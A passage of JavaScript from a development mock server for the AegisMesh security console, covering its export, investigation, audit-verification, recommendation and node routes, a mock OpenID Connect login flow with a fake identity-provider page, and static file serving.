    return send(res, 200, { honeytokens: honeytokensView(tokens, sn.events, w), bounds: sn.bounds });
  }

  if (m === 'GET' && p === '/digest') {
    const w = catalogWindow(DIGEST_WINDOWS);
    if (!w) return;
    const sn = snap();
    const body = digestOf({
      window: w, snap: sn, sessions: sessionsOf(T.name, sn.events), rules: CATALOG_RULES,
      investigations: [...T.investigations.values()].filter((i) => !i.archived_at),
    });
    if (ROUND11) {
      const now = Date.now();
      Object.assign(body, {
        visitor_events: body.totals.events - body.totals.correlation_signal, previous_visitor_events: body.previous_totals.events - body.previous_totals.correlation_signal,
        visit_groups: groupsOf(w, !perms.includes('evidence.read')),
        ...(ROUND12 ? { visitor_memory: memoryOf(T).status, visitors: visitorsOf(T, now - WINDOW_MS[w], now) } : {}),
        ...(ROUND13 ? (() => { const readings = readingCounts(sessionsOf(T.name, sn.events).filter((x) => Date.parse(x.last_seen) >= now - WINDOW_MS[w]).map((x) => withInsight(x, sn))); return { readings, sessions_consistent_with_automation: readings.likely_automated }; })() : {}),
        window_coverage: coverOf(T, now - WINDOW_MS[w], now, sn), previous_window_coverage: coverOf(T, now - 2 * WINDOW_MS[w], now - WINDOW_MS[w], sn),
      });
    }
    return send(res, 200, body);
  }

  // One scope for the three export routes: its events, and for a window
  // (round 12) the filters of the visit list and the remembered visitors.
  const FILTERS12 = ['severity', 'reading', 'rule', 'group'];
  const exportScope = (action) => {
    const window = url.searchParams.get('window') || '';
    if (!strictQuery(['session', 'source', 'investigation', ...(ROUND11 ? ['campaign'] : []), 'window', ...(ROUND12 && window ? FILTERS12 : []), ...(ROUND13 && window ? ['include'] : []), ...(action ? ['format'] : [])])) return null;
    const scopes = ['session', 'source', 'investigation', 'campaign', 'window'].filter((k) => url.searchParams.has(k));
    if (scopes.length !== 1 || !url.searchParams.get(scopes[0])) { fail(res, 'invalid_argument', 'exactly one scope is required'); return null; }
    if (!need('evidence.export', action || 'export.plan', scopes[0] === 'source' ? '' : url.searchParams.get(scopes[0]))) return null;
    const sn = snap();
    const v = url.searchParams.get(scopes[0]);
    const now = Date.now();
    const of = (list, scope, target = '', more = {}) => ({ sn, events: list, scope, target, since: 0, until: now, filters: {}, include: '', kind: scopes[0], cover: { status: 'full', since: '', until: new Date(now).toISOString() }, ...more });
    // What is asked for by name is whole here; a case says how many it lacks.
    if (scopes[0] === 'session') {
      const found = findSession(v);
      return found && of(found.session._events, 'one visit', v);
    }
    if (scopes[0] === 'source') {
      if (Buffer.byteLength(v) > 255) { fail(res, 'invalid_argument', 'source too long'); return null; }
      return of(sn.events.filter((e) => e.source === v), 'one address');
    }
    if (scopes[0] === 'investigation') {
      const inv = T.investigations.get(v);
      if (!inv) { fail(res, 'not_found', 'investigation not found'); return null; }
      const list = inv.event_ids.map((id) => T.localById(id)).filter(Boolean);
      const lacks = inv.event_ids.length - list.length;
      return of(list, 'the events attached to one case', inv.id, lacks ? { missing: { since: '', until: new Date(now).toISOString(), covers_since: '', complete: false, limited_by: 'case_events_unavailable', note: `${lacks} of ${inv.event_ids.length} attached events are missing: they have no kept copy and can no longer be opened.` } } : {});
    }
    if (scopes[0] === 'campaign') {
      const hit = campaignsOf(sessionsOf(T.name, sn.events)).find((c) => c.id === v);
      if (!hit) { fail(res, 'not_found', 'campaign is not present in the retained analysis sample'); return null; }
      return of(hit._members.flatMap((mem) => mem.session._events), 'the visits of one campaign', v);
    }
    if (!WINDOW_MS[v]) { fail(res, 'invalid_argument', 'window must be 1h, 24h or 7d'); return null; }
    const since = now - WINDOW_MS[v];
    const filters = Object.fromEntries(FILTERS12.map((k) => [k, url.searchParams.get(k) || '']).filter(([, x]) => x));
    const include = url.searchParams.get('include') || '';
    const filtered = Object.keys(filters).length > 0;
    if (url.searchParams.has('include') && (!filtered || !['visits', 'visitors'].includes(include))) { fail(res, 'invalid_argument', 'invalid query or cursor'); return null; }
    let list = sn.events.filter((e) => Date.parse(e.time) >= since);
    const whole = list;
    if (filtered) {
      const matches = sessionFilter(filters, CATALOG_RULES);
      if (typeof matches === 'string') { fail(res, 'invalid_argument', `invalid ${matches}`); return null; }
      list = sessionsOf(T.name, sn.events).filter((x) => Date.parse(x.last_seen) >= since).map((x) => ({ ...withInsight(x, sn), _events: x._events })).filter(matches).flatMap((x) => x._events);
      if (include === 'visitors') { const who = new Set(list.map((e) => e.source)); list = whole.filter((e) => who.has(e.source)); }
    }
    const said = Object.entries(filters).map(([k, x]) => `${k} ${x}${k === 'severity' && x !== 'critical' ? ' or above' : ''}`).join(', ');
    return of(list, ROUND13 ? scopeText(v, said, include) : said ? `visits of the last ${v} with ${said}` : `the last ${v}`, '', { since, window: v, filters, include: filtered ? include || 'visits' : '', cover: coverOf(T, since, now) });
  };
  // The addresses of a scope: those with events at hand and, for a window,
  // those only the memory knows.
  const addressesOf = (x) => {
    const left = excluded(ROUND11 ? x.events : []);
    const ind = indicatorsOf(ROUND11 ? x.events.filter(left.keep) : x.events);
    const more = ROUND12 && x.window ? rememberedAddresses({ memory: memoryOf(T), since: x.since, have: new Set(x.events.map((e) => e.source)), filters: x.filters }) : { add: [], undecided: 0 };
    for (const a of more.add) ind.list.push({ indicator: a.source, type: a.source.includes(':') ? 'ipv6-addr' : 'ipv4-addr', first: a.first, last: a.last, refs: new Set(['remembered']) });
    const known = ROUND12 ? memoryOf(T) : null;
    const reach = known && x.window ? visitorsOf(T, x.since, x.until).period : null;
    return { left, ind, more, period: x.missing || (reach && !more.undecided ? reach : periodOf(x.cover)), keys: ind.list.length + left.addresses + ind.skippedSources };
  };

  if (ROUND12 && m === 'GET' && p === '/export/plan') {
    const x = exportScope('');
    if (!x) return;
    const a = addressesOf(x);
    const reasons = Object.fromEntries(a.left.reasons.split(', ').map((y) => y.split(' ')).filter((y) => y.length === 2).map(([k, n]) => [k, Number(n)]));
    const plan = exportPlan({ scope: x.scope, events: x.events, addresses: a.ind.list.length, notAddress: a.ind.skippedSources, reasons, fromMemory: a.more.add.length, undecided: a.more.undecided, period: x.missing || periodOf(x.cover), addressPeriod: a.period });
    return send(res, 200, ROUND13 ? namedPlan(plan, { name: exportNaming(x), include: x.include, onlyRemembered: a.more.add.length, partly: 0 }) : plan);
  }
  const coversHeaders = (x, period) => (ROUND12 ? { 'X-AegisMesh-Scope': x.scope, 'X-AegisMesh-Complete': String(period.complete), 'X-AegisMesh-Covers-Since': period.covers_since, 'X-AegisMesh-Limited-By': period.limited_by } : {});

  if (m === 'GET' && p === '/export/events') {
    const format = url.searchParams.get('format');
    if (!EXPORT_FORMATS.includes(format)) return fail(res, 'invalid_argument', 'format must be cef, syslog-rfc5424, otlp-json or ecs');
    const x = exportScope('export.events');
    if (!x) return;
    audit(who.name, who.role, 'export.events', x.target, 'ok', remote);
    return attachment(renderEvents(format, x.events.map(summaryOf)), EXPORT_TYPES[format], ROUND13 ? exportNaming(x).events(format) : EXPORT_NAMES[format], x.sn, coversHeaders(x, x.missing || periodOf(x.cover)));
  }

  if (m === 'GET' && p === '/export/indicators') {
    const format = url.searchParams.get('format');
    if (!['stix', 'csv', 'txt'].includes(format)) return fail(res, 'invalid_argument', 'format must be stix, csv or txt');
    const x = exportScope('export.indicators');
    if (!x) return;
    const { left, ind, more, period, keys } = addressesOf(x);
    // STIX is far larger than the lists: before round 12 a busy window did
    // not fit.
    if (ROUND11 && !ROUND12 && format === 'stix' && x.events.length > 2500) return fail(res, 'unavailable', 'indicator download exceeds limits; choose csv or txt, which are far smaller than stix, or narrow the scope');
    audit(who.name, who.role, 'export.indicators', x.target, 'ok', remote);
    const name = { stix: 'aegismesh-indicators.json', csv: 'aegismesh-indicators.csv', txt: 'aegismesh-indicators.txt' }[format];
    const type = { stix: 'application/json', csv: 'text/csv; charset=utf-8', txt: 'text/plain; charset=utf-8' }[format];
    return attachment(renderIndicators(format, ind), type, ROUND13 ? exportNaming(x).addresses(format) : name, x.sn, {
      'X-AegisMesh-Skipped-Non-IP-Sources': String(ind.skippedSources), 'X-AegisMesh-Skipped-Non-IP-Events': String(ind.skippedEvents),
      ...(ROUND11 ? { 'X-AegisMesh-Indicators': String(ind.list.length), 'X-AegisMesh-Excluded-Addresses': String(left.addresses), 'X-AegisMesh-Excluded-Events': String(left.events), 'X-AegisMesh-Excluded-Reasons': left.reasons } : {}),
      ...coversHeaders(x, period), ...(ROUND12 ? { 'X-AegisMesh-Source-Keys': String(keys), 'X-AegisMesh-Indicators-From-Memory': String(more.add.length), 'X-AegisMesh-Undecided-Addresses': String(more.undecided) } : {}),
    });
  }

  const invReport = p.match(/^\/investigations\/([^/]+)\/report$/);
  if (m === 'GET' && invReport) {
    if (!strictQuery([])) return;
    const id = decodeURIComponent(invReport[1]);
    if (!need('reports.download', 'investigation.report', id)) return;
    const inv = T.investigations.get(id);
    if (!inv) return fail(res, 'not_found', 'investigation not found');
    const resolved = inv.event_ids.map((x) => T.localById(x)).filter(Boolean);
    audit(who.name, who.role, 'investigation.report', id, 'ok', remote);
    return attachment(renderReport({ scope: `Investigation ${id}`, title: inv.title, events: resolved, notes: inv.notes, unresolved: inv.event_ids.length - resolved.length }), 'text/markdown; charset=utf-8', 'aegismesh-observation-report.md', snap());
  }

  if (m === 'GET' && p === '/recommendations') {
    const limit = Number(url.searchParams.get('limit') || 20);
    if (!Number.isInteger(limit) || limit < 0 || limit > 1000) return fail(res, 'invalid_argument', 'limit must be within 0..1000');
    // Recommendations use local evidence only (contract).
    const sigs = T.localEvents().filter((e) => e.classification !== 'interaction').slice(0, limit);
    return send(res, 200, {
      schema: 'aegismesh.recommendation/v1', mode: 'dry_run', interpretation: 'signal_not_incident', kind: 'recommendation', status: 'proposed',
      recommendations: sigs.map((e) => ({
        schema: 'aegismesh.recommendation/v1', mode: 'dry_run', interpretation: 'signal_not_incident', kind: 'recommendation', status: 'proposed',
        classification: e.classification, sensor_id: e.sensor.id, sensor_kind: e.sensor.kind, id: `rec_${e.id.slice(0, 12)}`,
        rule_ids: e.rule_ids,
        summary: e.classification === 'canary_invocation' ? 'A canary invocation was observed; review the linked evidence and decoy configuration.' : 'A correlation signal links several observations from one source; review them together.',
        operator_review: 'Confirm the decoy is still isolated and that no production credential matches the canary.',
        next_steps: ['Open the linked evidence and read the stored envelope.', 'Check whether the source appears in other sensors.'],
        evidence: (e._cites || [e.id]).map((id) => ({ event_id: id, payload_sha256: createHash('sha256').update(id).digest('hex'), integrity_scope: 'observation_payload_only', verification: 'payload_hash_consistent' })),
        false_positive_notes: ['Internal vulnerability scanners trigger the same pattern.'],
        ...(e._cites ? { source_resolution: { resolved: e._cites.length, unresolved: 0 } } : {}),
      })),
    });
  }

  if (m === 'GET' && p === '/node') {
    // Node metadata belongs to the local tenant; others get 404.
    if (!T.local) return fail(res, 'not_found', 'no local node in this tenant');
    return send(res, 200, {
      instance: 'node-dev-01', version: { version: '0.3.0-dev', commit: 'mock', go: 'go1.25' },
      started_at: new Date(now - 26 * 3600e3).toISOString().replace(/\.\d+Z$/, 'Z'), uptime_seconds: Math.floor((Date.now() - now) / 1000) + 26 * 3600,
      // As the server computes it: every sensor up, storage healthy, disk not low.
      healthy: LOSS !== 'disk' && [...SENSORS, ...AI_SENSORS].every((x) => x.state === 'running'),
      sensors: { wanted: [...SENSORS, ...AI_SENSORS].length, started: [...SENSORS, ...AI_SENSORS].filter((x) => x.state === 'running').length }, bus: lossFields().bus,
      storage: { healthy: true, ...lossFields().storage, segments: 3, bytes: 18_874_368, encrypted: false, retention: { max_events: 100000, max_age_days: 30 } },
      // Accepting hubs report history "unavailable": forwarded copies are live-only.
      index: { events: events.length, capacity: 50000, oldest: events[events.length - 1].time, history: T.fleet.accepting ? 'unavailable' : 'complete' },
      console: { listen: `${HOST}:${PORT}`, tls: false, session_ttl_seconds: SESSION_TTL },
    });
  }

  // Round 8: who an investigation can be assigned to (principals whose
  // role includes investigations.read, enabled, in this tenant).
  if (ROUND8 && p === '/investigations/assignees' && m === 'GET') {
    if (!strictQuery([])) return;
    if (!need('investigations.write', 'investigation.assignees')) return;
    return send(res, 200, { assignees: assignees(T) });
  }
  if (p === '/investigations' && m === 'GET') {
    const status = url.searchParams.get('status') || '';
    if (status && !['open', 'monitoring', 'closed'].includes(status)) return fail(res, 'invalid_argument', 'bad status');
    const assignee = ROUND8 ? url.searchParams.get('assignee') || '' : '';
    const target = assignee === 'me' ? s.account_id : assignee === 'none' ? null : assignee;
    const archived = ROUND11 && url.searchParams.get('archived') === 'true';
    const list = [...T.investigations.values()].filter((i) => Boolean(i.archived_at) === archived && (!status || i.status === status) && (!assignee || (i.assignee || null) === target)).sort((a, b) => b.updated_at.localeCompare(a.updated_at));
    return send(res, 200, { investigations: list.map((i) => invView(T, i, false)) });
  }
  if (p === '/investigations' && m === 'POST') {
    if (!need('investigations.write', 'investigation.create')) return;
    let b;
    try { b = await readBody(req, ['title', 'priority', 'event_ids']); } catch (err) { return fail(res, 'invalid_argument', err.message); }
    if (typeof b.title !== 'string' || !b.title.trim() || b.title.length > 200) return fail(res, 'invalid_argument', 'title is required (≤200 chars)');
    const ids = Array.isArray(b.event_ids) ? b.event_ids : [];
    if (ids.length > 200 || ids.some((x) => !/^[0-9a-f]{32}$/.test(x))) return fail(res, 'invalid_argument', 'bad event_ids');
    if (ids.some((x) => !T.localById(x))) return fail(res, 'not_found', 'event not in index');
    const inv = newInv(T, b.title.trim(), b.priority || 'medium', ids, who.name, 'open', { byId: s.account_id });
    for (const id of ids) inv.kept[id] = { at: inv.created_at };
    if (ids.length) pushActivity(inv, { at: inv.created_at, actorId: s.account_id, actorName: who.name, kind: 'attach', detail: `${ids.length} event${ids.length === 1 ? '' : 's'}` });
    audit(who.name, who.role, 'investigation.create', inv.id, 'ok', remote);
    return send(res, 201, invView(T, inv, true));
  }
  // Round 12: what deleting a case for good would destroy. Writes nothing.
  if (ROUND12 && m === 'GET' && (mm = /^\/investigations\/([A-Za-z0-9_.-]+)\/deletion$/.exec(p))) {
    if (!need('investigations.delete', 'investigation.delete', mm[1])) return;
    const inv = T.investigations.get(mm[1]);
    if (!inv) return fail(res, 'not_found', 'no such investigation');
    const others = new Set([...T.investigations.values()].filter((i) => i.id !== inv.id).flatMap((i) => Object.keys(i.kept)));
    return send(res, 200, { ...deletionOf(inv, { stored: (id) => Boolean(T.localById(id)) || others.has(id) }), ...(ROUND13 ? tallyOf(inv.event_ids.map((id) => T.localById(id)).filter(Boolean)) : {}) });
  }
  // Round 11: archive, restore and, for an archived case only, delete.
  if (ROUND11 && (mm = /^\/investigations\/([A-Za-z0-9_.-]+)(\/archive|\/restore)?$/.exec(p)) && m === (mm[2] ? 'POST' : 'DELETE')) {
    const inv = T.investigations.get(mm[1]);
    if (!inv) return fail(res, 'not_found', 'no such investigation');
    const verb = mm[2] ? mm[2].slice(1) : 'delete';
    if (!need(verb === 'delete' ? 'investigations.delete' : 'investigations.write', `investigation.${verb}`, inv.id)) return;
    if (verb === 'archive' && inv.archived_at) return refuse(res, 409, 'archived', 'investigation is archived');
    if (verb !== 'archive' && !inv.archived_at) return refuse(res, 409, 'not_archived', 'investigation is not archived');
    audit(who.name, who.role, `investigation.${verb}`, inv.id, 'ok', remote, ROUND12 && verb === 'delete' ? deletedDetail(inv, inv.event_ids.map((id) => T.localById(id)).filter(Boolean), ROUND13) : '');
    if (verb === 'delete') {
      T.investigations.delete(inv.id);
      const n = Object.keys(inv.kept).length;
      return send(res, 200, { deleted: true, id: inv.id, released: { events: inv.event_ids.length, kept_events: n, kept_bytes: n * 640, notes: inv.notes.length } });
    }
    Object.assign(inv, verb === 'archive' ? { archived_at: stamp(), archived_by: who.name } : { archived_at: null, archived_by: null });
    pushActivity(inv, { at: stamp(), actorId: s.account_id, actorName: who.name, kind: verb, detail: '' });
    return send(res, 200, invView(T, inv, true));
  }
  if ((mm = /^\/investigations\/([A-Za-z0-9_.-]+)(\/notes|\/events\/([0-9a-f]{32}))?$/.exec(p))) {
    const inv = T.investigations.get(mm[1]);
    if (!inv) return fail(res, 'not_found', 'no such investigation');
    if (inv.archived_at && m !== 'GET') return refuse(res, 409, 'archived', 'investigation is archived; restore it to change it');
    const touch = () => { inv.updated_at = new Date().toISOString().replace(/\.\d+Z$/, 'Z'); };
    const act = (kind, detail = '') => pushActivity(inv, { at: stamp(), actorId: s.account_id, actorName: who.name, kind, detail });
    if (!mm[2] && m === 'GET') return send(res, 200, invView(T, inv, true));
    if (!mm[2] && m === 'PATCH') {
      if (!need('investigations.write', 'investigation.update', inv.id)) return;
      let b;
      try { b = await readBody(req, ROUND8 ? ['title', 'status', 'priority', 'assignee'] : ['title', 'status', 'priority']); } catch (err) { return fail(res, 'invalid_argument', err.message); }
      if (b.status && !['open', 'monitoring', 'closed'].includes(b.status)) return fail(res, 'invalid_argument', 'bad status');
      if (b.priority && !['low', 'medium', 'high'].includes(b.priority)) return fail(res, 'invalid_argument', 'bad priority');
      if (b.title !== undefined && (typeof b.title !== 'string' || !b.title.trim() || b.title.length > 200)) return fail(res, 'invalid_argument', 'title is required (≤200 chars)');
      if ('assignee' in b && b.assignee !== null && !assignees(T).some((x) => x.id === b.assignee)) return fail(res, 'invalid_argument', 'assignee must be an existing principal with investigations.read');
      for (const k of ['status', 'priority', 'title']) if (b[k] !== undefined && b[k] !== inv[k]) act(k, `${inv[k]} → ${b[k]}`);
      const assigned = 'assignee' in b && b.assignee !== inv.assignee;
      if (assigned) act('assignee', `${principalName(inv.assignee) || 'unassigned'} → ${principalName(b.assignee) || 'unassigned'}`);
      const was = { status: inv.status, priority: inv.priority };
      const changed = ['title', 'status', 'priority'].filter((k) => b[k] !== undefined && b[k] !== inv[k]);
      Object.assign(inv, b);
      touch();
      audit(who.name, who.role, 'investigation.update', inv.id, 'ok', remote, ROUND13
        ? [`fields=${changed.join(',') || 'none'}`, ...['status', 'priority'].filter((k) => was[k] !== inv[k]).map((k) => `${k}=${inv[k]} ${k}_was=${was[k]}`)].join(' ')
        : Object.keys(b).join(','));
      if (assigned && b.assignee && b.assignee !== s.account_id) {
        notify(T, { kind: 'assignment', severity: 'medium', for: b.assignee, title: 'You were assigned an investigation', summary: `${who.name} assigned you "${inv.title}".`, link: { route: 'investigation', id: inv.id } });
      }
      return send(res, 200, invView(T, inv, true));
    }
    if (mm[2] === '/notes' && m === 'POST') {
      if (!need('investigations.write', 'investigation.note', inv.id)) return;
      let b;
      try { b = await readBody(req, ['text']); } catch (err) { return fail(res, 'invalid_argument', err.message); }
      if (typeof b.text !== 'string' || !b.text.trim() || [...b.text].length > 4000) return fail(res, 'invalid_argument', 'text is required (≤4000 chars)');
      inv.notes.push({ id: hex(8), time: new Date().toISOString().replace(/\.\d+Z$/, 'Z'), author: who.name, text: b.text });
      act('note');
      touch();
      audit(who.name, who.role, 'investigation.note', inv.id, 'ok', remote);
      return send(res, 201, invView(T, inv, true));
    }
    if (mm[3] && (m === 'PUT' || m === 'DELETE')) {
      const action = m === 'PUT' ? 'investigation.attach' : 'investigation.detach';
      if (!need('investigations.write', action, inv.id)) return;
      if (m === 'PUT') {
        if (!T.localById(mm[3])) return fail(res, 'not_found', 'event not in index');
        if (!inv.event_ids.includes(mm[3])) {
          if (inv.event_ids.length >= 200) return fail(res, 'conflict', 'investigation already holds 200 events');
          inv.event_ids.push(mm[3]);
          act('attach', mm[3]);
        }
        // A copy is stored now, also for one that had none.
        inv.kept[mm[3]] ||= { at: stamp() };
        delete inv.unkept[mm[3]];
      } else if (inv.event_ids.includes(mm[3])) {
        // The mock's store still has what its index holds. An altered copy, or
        // one of an event that is nowhere else, is the last trace.
        const k = inv.kept[mm[3]];
        if (ROUND11 && k && (k.altered || !T.localById(mm[3])) && !perms.includes('investigations.delete')) return refuse(res, 403, 'last_copy', 'no other lasting copy of this event could be confirmed in the stored evidence or in another investigation; detaching would destroy it and needs investigations.delete');
        delete inv.kept[mm[3]];
        inv.event_ids = inv.event_ids.filter((x) => x !== mm[3]);
        act('detach', mm[3]);
      }
      touch();
      audit(who.name, who.role, action, inv.id, 'ok', remote, mm[3]);
      return send(res, 200, invView(T, inv, true));
    }
  }

  if (m === 'GET' && p === '/audit') {
    if (!need('audit.read', 'audit.read')) return;
    const action = url.searchParams.get('action') || '';
    const actor = url.searchParams.get('actor') || '';
    audit(who.name, who.role, 'audit.read', '', 'ok', remote);
    const list = T.audit.slice().reverse().filter((r) => (!action || r.action === action) && (!actor || r.actor === actor));
    const pg = paginate(list, url);
    if (pg.error) return fail(res, 'invalid_argument', pg.error);
    return send(res, 200, { records: ROUND12 ? pg.page.map((x) => ({ ...x, label: auditLabel(x.action, x.outcome) })) : pg.page, next_cursor: pg.next });
  }
  if (m === 'GET' && p === '/audit/verify') {
    if (!need('audit.read', 'audit.verify')) return;
    audit(who.name, who.role, 'audit.verify', '', 'ok', remote);
    let prev = '0'.repeat(64);
    for (const r of T.audit) {
      const { hash, ...rest } = r;
      if (r.prev_hash !== prev || createHash('sha256').update(JSON.stringify(rest)).digest('hex') !== hash) {
        return send(res, 200, { verified: false, records: T.audit.length, first_invalid_seq: r.seq, error: `hash mismatch at seq ${r.seq}` });
      }
      prev = hash;
    }
    return send(res, 200, { verified: true, records: T.audit.length, first_invalid_seq: 0, error: '' });
  }

  if (await T.fleet({ req, res, url, p, m, need, record: audit, who, remote, send, fail, readBody })) return;

  return fail(res, 'not_found', 'no such endpoint');
}

// ---- OIDC (fake provider hop) ----------------------------------------------
//
// Mirrors the contract's browser-visible behavior only: login sets a short
// pre-login cookie bound to a single-use state and redirects to the
// provider; the callback accepts a fixed parameter set, discards provider
// text, and redirects to "/" (session cookie set) or to
// "/#/login?error=<code>". The provider is a page on this mock.

const OIDC_ERRORS = ['unavailable', 'rate_limited', 'invalid_request', 'invalid_state', 'invalid_identity', 'access_denied'];
const pending = new Map(); // state → { binding, expires }
const OIDC_COOKIE = 'aegismesh_oidc';

function redirect(res, location, cookies = []) {
  res.writeHead(302, securityHeaders({ Location: location, 'Cache-Control': 'no-store', ...(cookies.length ? { 'Set-Cookie': cookies } : {}) }));
  res.end();
}

const clearOidcCookie = `${OIDC_COOKIE}=; Path=/api/v1/auth/oidc; HttpOnly; SameSite=Lax; Max-Age=0`;
const loginError = (res, code) => redirect(res, `/#/login?error=${code}`, [clearOidcCookie]);

function oidcRoute(req, res, url, p, m, remote) {
  if (!OIDC_AUTH) return fail(res, 'not_found', 'OIDC is not configured');
  if (m !== 'GET') return fail(res, 'not_found', 'no such endpoint');
  const now2 = Date.now();
  for (const [k, v] of pending) if (v.expires < now2) pending.delete(k);

  if (p === '/auth/oidc/login') {
    if (pending.size >= 128) return loginError(res, 'rate_limited');
    const state = randomBytes(16).toString('base64url');
    const binding = randomBytes(16).toString('base64url');
    pending.set(state, { binding, expires: now2 + 120e3 });
    return redirect(res, `/__mock/idp/authorize?state=${state}`, [`${OIDC_COOKIE}=${binding}; Path=/api/v1/auth/oidc; HttpOnly; SameSite=Lax; Max-Age=120`]);
  }

  if (p === '/auth/oidc/callback') {
    const allowed = ['state', 'code', 'error', 'error_description', 'iss', 'session_state'];
    const keys = [...url.searchParams.keys()];
    if (keys.some((k) => !allowed.includes(k)) || keys.length !== new Set(keys).size) return loginError(res, 'invalid_request');
    const state = url.searchParams.get('state') || '';
    const entry = pending.get(state);
    pending.delete(state); // single use, whatever happens next
    const m2 = new RegExp(`(?:^|;\\s*)${OIDC_COOKIE}=([A-Za-z0-9_-]+)`).exec(req.headers.cookie || '');
    if (!entry || !m2 || m2[1] !== entry.binding) return loginError(res, 'invalid_state');
    // The provider's error and error_description are discarded.
    if (url.searchParams.has('error')) return loginError(res, 'access_denied');
    const code = url.searchParams.get('code');
    if (!code) return loginError(res, 'invalid_request');
    if (code === 'outage') return loginError(res, 'unavailable');
    if (code === 'busy') return loginError(res, 'rate_limited');
    const id = IDENTITIES.get(code);
    if (!id) return loginError(res, 'invalid_request');
    const claims = { issuer: oidcIssuer(), subject: id.sub };
    if (!id.role || !id.tenants.length) {
      if (TENANTS.length === 1) record(localTenant, '', '', 'session.oidc_denied', '', 'denied', remote, '', claims);
      return loginError(res, 'invalid_identity');
    }
    // Initial tenant: the first mapped membership in sorted order.
    const sorted = [...id.tenants].sort();
    const old = cookieSession(req);
    if (old) { sessions.delete(old.id); endStreams(old.id); }
    const { sid, s: sess } = newSession({
      name: id.name, role: id.role, auth_method: 'oidc', tenant: sorted[0], tenants: [...id.tenants],
      account_id: accounts.touchOidc(id.sub, id.name, id.role, id.tenants), remote, client: clientFamily(req.headers['user-agent']),
    });
    record(tenants.get(sess.tenant), id.name, id.role, 'session.oidc_login', '', 'ok', remote, '', claims);
    return redirect(res, '/', [sessionCookie(sid), clearOidcCookie]);
  }
  return fail(res, 'not_found', 'no such endpoint');
}

// The fake identity provider's page: plain links back to the callback, one
// per synthetic identity and per failure. Development only.
function idpPage(res, url) {
  const state = url.searchParams.get('state') || '';
  const safe = /^[A-Za-z0-9_-]{1,64}$/.test(state) ? state : '';
  const cb = (q) => `/api/v1/auth/oidc/callback?${q}`;
  const rows = [
    ['Sign in as ada (admin, every tenant)', cb(`state=${safe}&code=ada&iss=${encodeURIComponent(oidcIssuer())}`)],
    ['Sign in as ana (analyst, every tenant)', cb(`state=${safe}&code=ana`)],
    ['Sign in as vera (viewer, local tenant only)', cb(`state=${safe}&code=vera`)],
  ];
  const failures = [
    ['Deny consent (access_denied, with provider text)', cb(`state=${safe}&error=access_denied&error_description=${encodeURIComponent('<b>Provider says:</b> call 555-0100')}`)],
    ['Identity with no operator mapping (invalid_identity)', cb(`state=${safe}&code=nobody`)],
    ['Wrong state (invalid_state)', cb('state=forged-state&code=ada')],
    ['Missing code (invalid_request)', cb(`state=${safe}`)],
    ['Provider outage (unavailable)', cb(`state=${safe}&code=outage`)],
    ['Too many attempts (rate_limited)', cb(`state=${safe}&code=busy`)],
  ];
  const esc = (v) => String(v).replace(/[&<>"]/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;' }[c]));
  const list = (items) => `<ul class="menu__list stack">${items.map(([t, h]) => `<li><a class="btn btn--block" href="${esc(h)}">${esc(t)}</a></li>`).join('')}</ul>`;
  const html = `<!doctype html><html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width, initial-scale=1">
<title>Mock identity provider</title>
<link rel="stylesheet" href="/assets/css/tokens.css"><link rel="stylesheet" href="/assets/css/base.css"><link rel="stylesheet" href="/assets/css/components.css"><link rel="stylesheet" href="/assets/css/app.css">
</head><body><main class="login"><div class="login__card">
<h1>${esc(OIDC_DISPLAY_NAME)}</h1>
<p class="muted">Development mock of an OpenID Connect provider. Nothing here is real: choose who to be, or which failure to send back.</p>
${safe ? '' : '<p class="banner banner--warn">No valid state in this request: every choice below will fail as invalid_state.</p>'}
<h2 class="field__label">Identities</h2>${list(rows)}
<h2 class="field__label">Failures</h2>${list(failures)}
</div></main></body></html>`;
  res.writeHead(200, securityHeaders({ 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' }));
  res.end(html);
}

// ---- Static files ------------------------------------------------------------
//
// Mirrors the server: non-index assets negotiate gzip (text, JS, JSON, SVG
// above 256 bytes, when smaller), carry a representation-specific strong
// SHA-256 ETag, Cache-Control: no-cache and Vary: Accept-Encoding, and answer
// a matching If-None-Match with 304. index.html stays no-store, uncompressed,
// without an ETag. Ranges are ignored.

const staticCache = new Map(); // file → { raw, gz, etagRaw, etagGz }
const etagOf = (buf) => `"${createHash('sha256').update(buf).digest('hex')}"`;

// q-values for gzip and identity from Accept-Encoding.
function acceptEncoding(header) {
  const q = { gzip: 0, identity: 1, star: null };
  if (header === undefined) return q;
  for (const part of String(header).split(',')) {
    const [name, ...params] = part.trim().toLowerCase().split(';');
    if (!name) continue;
    const qp = params.map((x) => x.trim()).find((x) => x.startsWith('q='));
    const v = qp ? Number(qp.slice(2)) : 1;
    const val = Number.isFinite(v) ? v : 0;
    if (name === 'gzip' || name === 'x-gzip') q.gzip = val;
    else if (name === 'identity') q.identity = val;
    else if (name === '*') q.star = val;
  }
  if (q.star !== null) {
    if (!/gzip/.test(header)) q.gzip = q.star;
    if (!/identity/.test(header)) q.identity = q.star;
  }
  return q;
}

function ifNoneMatch(header, etag) {
  if (!header) return false;
  return header.split(',').map((x) => x.trim().replace(/^W\//, '')).some((x) => x === '*' || x === etag);
}

async function serveSite(res, url) {
  let rel;
  try { rel = decodeURIComponent(url.pathname.slice('/__site'.length)); } catch { return fail(res, 'not_found', 'not found'); }
  if (rel === '/') rel = '/index.html';
  const file = path.resolve(SITE_DIR, `.${rel}`);
  if (!file.startsWith(SITE_DIR + path.sep)) return fail(res, 'not_found', 'not found');
  const type = TYPES[path.extname(file)];
  if (!type) return fail(res, 'not_found', 'not found');
  try {
    const raw = await readFile(file);
    res.writeHead(200, securityHeaders({ 'Content-Type': type, 'Cache-Control': 'no-store' }));
    return res.end(raw);
  } catch {
    return fail(res, 'not_found', 'not found');
  }
}

async function serveStatic(req, res, url) {
  let rel;
  try { rel = decodeURIComponent(url.pathname); } catch { return fail(res, 'not_found', 'not found'); }
  if (rel === '/') rel = '/index.html';
  const file = path.resolve(STATIC, `.${rel}`);
  if (!file.startsWith(STATIC + path.sep)) return fail(res, 'not_found', 'not found');
  const type = TYPES[path.extname(file)];
  if (!type) return fail(res, 'not_found', 'not found');
  let entry = staticCache.get(file);
  try {
    const raw = await readFile(file);
    if (!entry || !entry.raw.equals(raw)) {
      const gz = raw.length > 256 && path.extname(file) !== '.woff2' ? gzipSync(raw, { level: 9 }) : null;
      entry = { raw, gz: gz && gz.length < raw.length ? gz : null };
      entry.etagRaw = etagOf(raw);
      entry.etagGz = entry.gz ? etagOf(entry.gz) : '';
      staticCache.set(file, entry);
    }
  } catch {
